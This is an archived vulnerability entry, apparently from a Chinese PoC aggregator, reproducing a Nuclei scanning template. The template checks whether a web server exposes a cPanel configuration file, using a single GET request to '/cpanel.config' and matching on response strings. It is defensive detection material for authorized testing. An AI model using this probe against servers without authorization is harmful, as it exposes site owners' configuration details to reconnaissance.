---
title: 'cpanel-config: cPanel Configuration - File Disclosure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: cpanel-config
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/cpanel-config.yaml
biupoc_url: https://poc.biu.life/ti/CjIAsGt9Q0kHd2bbhuN7dbLjxXcblZ-DLF1vf6AVo3YoB6j-F1D-lxtyLpLTQ7jzCoCXRalgjreY3atoQz23-11qzDsUfDM
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.7
- https://pentest-tools.com/vulnerabilities-exploits/cpanel-configuration-file-disclosure_26986
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/cpanel/cpanel-config.yaml
- https://docs.cpanel.net/knowledge-base/cpanel-product/the-cpanel-config-file/
- https://cxsecurity.com/issue/WLB-2008080065
- https://manage.accuwebhosting.com/knowledgebase/63/Locations-of-Common-Log-Files-and-Configuration-Files-for-cPanel-Services.html
- https://www.logicweb.com/knowledge-base/cpanel-whm/cpanel-directory-structure/
---

# cpanel-config: cPanel Configuration - File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CjIAsGt9Q0kHd2bbhuN7dbLjxXcblZ-DLF1vf6AVo3YoB6j-F1D-lxtyLpLTQ7jzCoCXRalgjreY3atoQz23-11qzDsUfDM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：cpanel-config
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

cPanel configuration file is exposed and accessible, potentially leading to sensitive information disclosure.

## PoC

```yaml
id: cpanel-config

info:
  name: cPanel Configuration - File Disclosure
  author: DhiyaneshDk
  severity: medium
  description: |
    cPanel configuration file is exposed and accessible, potentially leading to sensitive information disclosure.
  metadata:
    verified: true
    max-request: 1
  tags: cpanel,config,exposure,discovery

http:
  - method: GET
    path:
      - "{{BaseURL}}/cpanel.config"

    matchers:
      - type: dsl
        dsl:
          - "contains_all(body, 'configuration','user','access_log=')"
          - "status_code == 200"
        condition: and
# digest: 490a00463044022046724c024398442587ee3f74b077fbc14d4446eb8d2e361d7fa0a3714bb858d802205db9a89ac68bb9848f5e6eed930e6b4d508b9654295057a4d0c71cc2f2a98736:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cpanel-config-cpanel-configuration-file-disclosure.yaml`](../../pocs/2025/2025_cpanel-config-cpanel-configuration-file-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/cpanel-config.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.7
- https://pentest-tools.com/vulnerabilities-exploits/cpanel-configuration-file-disclosure_26986
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/cpanel/cpanel-config.yaml
- https://docs.cpanel.net/knowledge-base/cpanel-product/the-cpanel-config-file/
- https://cxsecurity.com/issue/WLB-2008080065
- https://manage.accuwebhosting.com/knowledgebase/63/Locations-of-Common-Log-Files-and-Configuration-Files-for-cPanel-Services.html
- https://www.logicweb.com/knowledge-base/cpanel-whm/cpanel-directory-structure/
